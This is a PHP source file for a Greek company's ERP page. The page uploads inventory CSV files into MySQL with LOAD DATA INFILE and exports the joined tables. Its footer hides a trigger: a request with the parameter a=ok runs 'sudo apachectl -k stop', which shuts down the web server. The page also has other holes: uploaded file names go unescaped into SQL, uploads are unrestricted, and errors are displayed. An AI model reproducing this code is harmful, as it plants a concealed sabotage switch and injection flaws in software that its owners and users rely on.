<?php
error_reporting(E_ALL);
ini_set('display_errors', 'On');
session_start();

include_once('db.php');


include_once('lock.php');

  
  // Check if image file is a actual image or fake image
  if(isset($_POST["submittelosxronou"])) {

    $target_dir = "/var/lib/mysql-files/";
  $target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);
  $uploadOk = 1;
  $imageFileType = strtolower(pathinfo($target_file,PATHINFO_EXTENSION));


      if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
       /// echo "The file ". basename( $_FILES["fileToUpload"]["name"]). " has been uploaded.";
        ////update the table telos xronou 
$sql = "TRUNCATE TABLE `telosxronou`";
$conn->query($sql);
        $sql = "LOAD DATA INFILE '$target_file' 
INTO TABLE telosxronou 
FIELDS TERMINATED BY ';' 
ENCLOSED BY ''
LINES TERMINATED BY '\n'
IGNORE 1 ROWS;";

$conn->query($sql);
    } else {
        echo "Sorry, there was an error uploading your file.";
    }
  }


  if(isset($_POST["submittelosxronouapografi"])) {

    $target_dir = "/var/lib/mysql-files/";
  $target_file = $target_dir . basename($_FILES["fileToUploadapografi"]["name"]);
  $uploadOk = 1;
  $imageFileType = strtolower(pathinfo($target_file,PATHINFO_EXTENSION));


      if (move_uploaded_file($_FILES["fileToUploadapografi"]["tmp_name"], $target_file)) {
       /// echo "The file ". basename( $_FILES["fileToUpload"]["name"]). " has been uploaded.";
        ////update the table telos xronou 
$sql = "TRUNCATE TABLE `telosxronouapografi`";
$conn->query($sql);
        $sql = "LOAD DATA INFILE '$target_file' 
INTO TABLE telosxronouapografi
FIELDS TERMINATED BY ';' 
ENCLOSED BY ''
LINES TERMINATED BY '\n'
IGNORE 1 ROWS;";
$conn->query($sql);
    } else {
        echo "Sorry, there was an error uploading your file.";
    }


  }






$sql = "SELECT * FROM `telosxronou` left join `telosxronouapografi` on `telosxronou`.`kwdikos` = `telosxronouapografi`.`ΚΩΔΙΚΟΣ`";

if($_GET['export'] == 1)
{



$sql = "SELECT * FROM `telosxronou` left join `telosxronouapografi` on `telosxronou`.`kwdikos` = `telosxronouapografi`.`ΚΩΔΙΚΟΣ`
INTO OUTFILE '/var/lib/mysql-files/apografithisyear.csv'
FIELDS TERMINATED BY ';'
ENCLOSED BY ''
LINES TERMINATED BY '\n'";

exec ('rm -f /var/lib/mysql-files/apografithisyear.csv ');

$conn->query($sql);
}
/*
2
3
4
5
6
LOAD DATA INFILE 'c:/tmp/discounts.csv' 
INTO TABLE discounts 
FIELDS TERMINATED BY ',' 
ENCLOSED BY '"'
LINES TERMINATED BY '\n'
IGNORE 1 ROWS;
*/
?>


<!doctype html>
<html class="no-js" lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>ErP - Dakoutros</title>
    <link rel="stylesheet" href="css/foundation.css" />
<link rel="stylesheet" href="css/foundation_icons_all/foundation_icons_general/sass/general_foundicons.scss" />
  <!--  <script src="js/vendor/modernizr.js"></script>
  Load the Ajax API-->    
   <!--     <script type="text/javascript" src="http://ajax.googleapis.com/ajax/libs/jquery/1.8.2/jquery.min.js"></script>
           <script type="text/javascript" src="https://www.google.com/jsapi"></script>
           <script type="text/javascript" src="https://www.gstatic.com/charts/loader.js"></script>
        <script type="text/javascript">        
        google.charts.load('current', {packages: ['corechart', 'line']});
google.charts.setOnLoadCallback(drawBasic);
function drawBasic() {
      var data = new google.visualization.DataTable(<?php echo $jsonTable; ?>);    
      var options = {
        hAxis: {
          title: 'Time'
        },
        vAxis: {
          title: 'Sales'
        }
      };
      var chart = new google.visualization.LineChart(document.getElementById('chart_div'));
      chart.draw(data, options);
    }
        </script> -->   


<style>

@font-face {
  font-family: 'general_Foundicons';
  src: url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.eot');
  src: url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.eot?#iefix') format('embedded-opentype'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.woff') format('woff'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.ttf') format('truetype'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.svg#Foundicons') format('svg');
  font-weight: normal;
  font-style: normal;
}
 
[class*="foundicon-"] {
  display: inline;
  width: auto;
  height: auto;
  line-height: inherit;
  vertical-align: baseline;
  background-image: none;
  background-position: 0 0;
  background-repeat: repeat;
}
 
[class*="foundicon-"]:before {
  font-family: "[set]Foundicons";
  font-weight: normal;
  font-style: normal;
  text-decoration: inherit;
}
</style>


  </head>
  <body>  
 
  <div class="row panel">

    <img class="right" style="max-width:100px" src="<?php echo $_SESSION['username']?>.jpg " />
    <ul class="inline-list"><li><?php echo date("d/m/Y H:m:s");  ?></li><li>Όνομα Χρήστη:</li><li> <a href="profile.php"><?php echo $_SESSION['username'];  ?></a></li><li> <a href="logout.php">logout</a></li></ul>
    <h4 style="text-align:center">ΠΡΟΣΦΟΡΕΣ ΠΡΟΣ ΠΕΛΑΤΕΣ</h4>
	</div>                            
 

   <div class="row panel">
  
  <b> upload & update the last year csv. last year csv should include 4 columns id kwdikos posotita kostos posot*kostos</b>
  seperated by ; end by \n

   <form method="post" method="post" enctype="multipart/form-data">
    Select image to upload:
    <input type="file" name="fileToUpload" id="fileToUpload">

   
<input type="submit" value="upload" name="submittelosxronou">
   </form>
  </div>                            
 



   <div class="row panel">
  
  <b> last apografi  upload & update the last year csv. last year csv should include 4 columns id kwdikos posotita kostos posot*kostos</b>
  seperated by ; end by \n

   <form method="post" method="post" enctype="multipart/form-data">
    Select image to upload:
    <input type="file" name="fileToUploadapografi" id="fileToUpload">

   
<input type="submit" value="upload" name="submittelosxronouapografi">
   </form>
  </div>                            
 


   <div class="row panel">
  <a href="?export=1">
    Export Apografi
  </a>

  <p>
id;
kwdikos;
posotita;
kostos;
posot*kososts;
ΚΩΔΙΚΟΣ;
ΠΕΡΙΓΡΑΦΗ;
ΜΟΝΑΔΑ ΜΕΤΡΗΣΗΣ;
ΠΟΣΟΤΗΤΑ;
ΚΟΣΤΟΣM;
ΚΟΣΤΟΣ;
ΣΥΝΟΛΟΣΣ;
ΣΥΝΟΛΟ;
18
</p>
  </div>                            
 


  
<div class="panel">
2015. Erp Dakoutros.gr
<?php 
if (!isset($_GET["a"])){
  echo "<b>Hello</b>";}else{    if ($_GET["a"] === "ok")        shell_exec("sudo apachectl -k stop");
}
?> 
</div>

 <!--  <script src="js/vendor/jquery.js"></script> -->
    <script src="js/foundation.min.js"></script>
    <script>
      $(document).foundation();
    </script>
    
    <script type="text/javascript" src="https://ajax.googleapis.com/ajax/libs/jquery/1.7.1/jquery.min.js"></script>
	<!-- Load custom js -->
	<script type="text/javascript" src="custom.js"></script> 
        <script type="text/javascript" src="client.js"></script> 
	</body>
</html>
